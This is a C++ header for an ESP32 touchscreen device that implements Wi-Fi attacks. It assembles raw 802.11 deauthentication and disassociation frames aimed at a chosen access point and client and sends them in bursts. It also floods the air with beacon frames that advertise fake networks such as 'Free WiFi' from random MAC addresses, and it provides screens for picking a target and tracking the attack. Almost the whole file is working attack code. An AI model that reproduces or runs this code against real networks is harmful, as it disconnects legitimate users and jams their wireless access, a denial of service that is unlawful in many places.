#pragma once
#include <WiFi.h>
#include <esp_wifi.h>
#include "Display.h"
#include "Touch.h"
#include "WiFiSniffer.h"

// Deauth frame template
uint8_t deauthFrame[26] = {
    0xC0, 0x00, 0x00, 0x00,  // Frame control, duration
    0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,  // Destination (broadcast)
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00,  // Source (AP)
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00,  // BSSID (AP)
    0x00, 0x00,  // Sequence number
    0x07, 0x00   // Reason code (7 = class 3 frame from non-associated STA)
};

// Assoc sleep frame (power save)
uint8_t sleepFrame[26] = {
    0xA0, 0x00, 0x00, 0x00,  // Frame control (disassoc actually for sleep)
    0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00,
    0x08, 0x00   // Reason: station sleeping
};

// Beacon spam frame template
uint8_t beaconFrame[128] = {
    0x80, 0x00, 0x00, 0x00,  // Beacon frame
    0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,  // Destination broadcast
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00,  // Source
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00,  // BSSID
    0x00, 0x00,  // Seq
    // Fixed parameters
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,  // Timestamp
    0x64, 0x00,  // Beacon interval
    0x31, 0x04,  // Capability info
    // SSID element
    0x00, 0x08,  // ID, length
    'E','S','P','3','2','-','C','Y','D'
};

bool attackRunning = false;
uint32_t attackStartTime = 0;
int attackPacketsSent = 0;

void setDeauthTarget(uint8_t* apBSSID, uint8_t* staMAC) {
    // Set destination (STA)
    memcpy(&deauthFrame[4], staMAC, 6);
    // Set source (AP)
    memcpy(&deauthFrame[10], apBSSID, 6);
    // Set BSSID (AP)
    memcpy(&deauthFrame[16], apBSSID, 6);
}

void setSleepTarget(uint8_t* apBSSID, uint8_t* staMAC) {
    memcpy(&sleepFrame[4], staMAC, 6);
    memcpy(&sleepFrame[10], apBSSID, 6);
    memcpy(&sleepFrame[16], apBSSID, 6);
}

void sendDeauthBurst(int count) {
    for (int i = 0; i < count; i++) {
        esp_wifi_80211_tx(WIFI_IF_STA, deauthFrame, sizeof(deauthFrame), false);
        delay(1);
        attackPacketsSent++;
    }
}

void sendSleepBurst(int count) {
    for (int i = 0; i < count; i++) {
        esp_wifi_80211_tx(WIFI_IF_STA, sleepFrame, sizeof(sleepFrame), false);
        delay(1);
        attackPacketsSent++;
    }
}

// Beacon spam
char spamSSIDs[10][33] = {
    "Free WiFi",
    "ESP32 Test",
    "CYD Beacon",
    "Hack Me",
    "Open Network",
    "Guest Access",
    "IoT Network",
    "Hidden SSID",
    "Test AP",
    "Jamal's WiFi"
};
int spamCount = 10;
bool spamRandom = false;

void sendBeaconSpam() {
    for (int i = 0; i < spamCount; i++) {
        // Randomize source MAC
        for (int j = 0; j < 6; j++) {
            beaconFrame[10 + j] = random(0, 256);
        }
        memcpy(&beaconFrame[16], &beaconFrame[10], 6);
        
        // Set SSID
        int ssidLen = strlen(spamSSIDs[i]);
        if (ssidLen > 32) ssidLen = 32;
        beaconFrame[37] = ssidLen;
        memcpy(&beaconFrame[38], spamSSIDs[i], ssidLen);
        
        int frameLen = 38 + ssidLen;
        esp_wifi_80211_tx(WIFI_IF_STA, beaconFrame, frameLen, false);
        delay(5);
        attackPacketsSent++;
    }
}

// Target selection UI
void drawTargetSelect() {
    tft.fillScreen(TFT_BLACK);
    tft.setTextSize(2);
    tft.setTextColor(TFT_WHITE, TFT_BLACK);
    tft.setCursor(30, 40);
    tft.print("Select Target");
    
    // AP list
    tft.setTextSize(1);
    tft.setCursor(10, 80);
    tft.print("=== Access Points ===");
    
    for (int i = 0; i < apCount && i < 8; i++) {
        int y = 100 + i * 20;
        if (i == selectedAP) {
            tft.fillRect(0, y, 320, 18, TFT_DARKCYAN);
        }
        tft.setCursor(10, y);
        char buf[64];
        sprintf(buf, "%s (%02X:%02X:%02X)", 
                apList[i].ssid,
                apList[i].bssid[3], apList[i].bssid[4], apList[i].bssid[5]);
        tft.print(buf);
    }
    
    // STA list
    tft.setCursor(10, 280);
    tft.print("=== Stations ===");
    
    int staStart = 300;
    for (int i = 0; i < staCount && i < 6; i++) {
        int y = staStart + i * 20;
        if (i == selectedSTA) {
            tft.fillRect(0, y, 320, 18, TFT_DARKRED);
        }
        tft.setCursor(10, y);
        char buf[64];
        sprintf(buf, "%02X:%02X:%02X:%02X:%02X:%02X", 
                staList[i].mac[0], staList[i].mac[1], staList[i].mac[2],
                staList[i].mac[3], staList[i].mac[4], staList[i].mac[5]);
        tft.print(buf);
    }
    
    drawBottomBar();
}

// Attack progress screen
void drawAttackScreen(const char* name) {
    tft.fillScreen(TFT_BLACK);
    tft.setTextSize(3);
    tft.setTextColor(TFT_RED, TFT_BLACK);
    tft.setCursor(30, 100);
    tft.print(name);
    
    tft.setTextSize(2);
    tft.setTextColor(TFT_WHITE, TFT_BLACK);
    tft.setCursor(50, 180);
    tft.print("Target:");
    
    if (selectedAP >= 0 && selectedAP < apCount) {
        tft.setCursor(50, 210);
        tft.print(apList[selectedAP].ssid);
    }
    
    tft.setCursor(50, 260);
    tft.print("Packets:");
    
    tft.setTextSize(4);
    tft.setTextColor(TFT_GREEN, TFT_BLACK);
    tft.setCursor(80, 300);
    char buf[16];
    sprintf(buf, "%d", attackPacketsSent);
    tft.print(buf);
    
    tft.setTextSize(2);
    tft.setTextColor(TFT_YELLOW, TFT_BLACK);
    tft.setCursor(50, 380);
    tft.print("Tap to STOP");
    
    drawBottomBar();
}

// Beacon spam config screen
void drawBeaconSpamConfig() {
    tft.fillScreen(TFT_BLACK);
    tft.setTextSize(2);
    tft.setTextColor(TFT_WHITE, TFT_BLACK);
    tft.setCursor(30, 50);
    tft.print("Beacon Spam Config");
    
    tft.setTextSize(1);
    for (int i = 0; i < spamCount && i < 10; i++) {
        int y = 100 + i * 25;
        tft.setCursor(20, y);
        char buf[40];
        sprintf(buf, "%d: %s", i + 1, spamSSIDs[i]);
        tft.print(buf);
    }
    
    tft.setTextSize(2);
    tft.setCursor(30, 380);
    tft.print("Tap START to begin");
    
    // Start button
    tft.fillRoundRect(80, 420, 160, 40, 8, TFT_GREEN);
    tft.setTextColor(TFT_BLACK, TFT_GREEN);
    tft.setCursor(110, 430);
    tft.print("START");
    
    drawBottomBar();
}
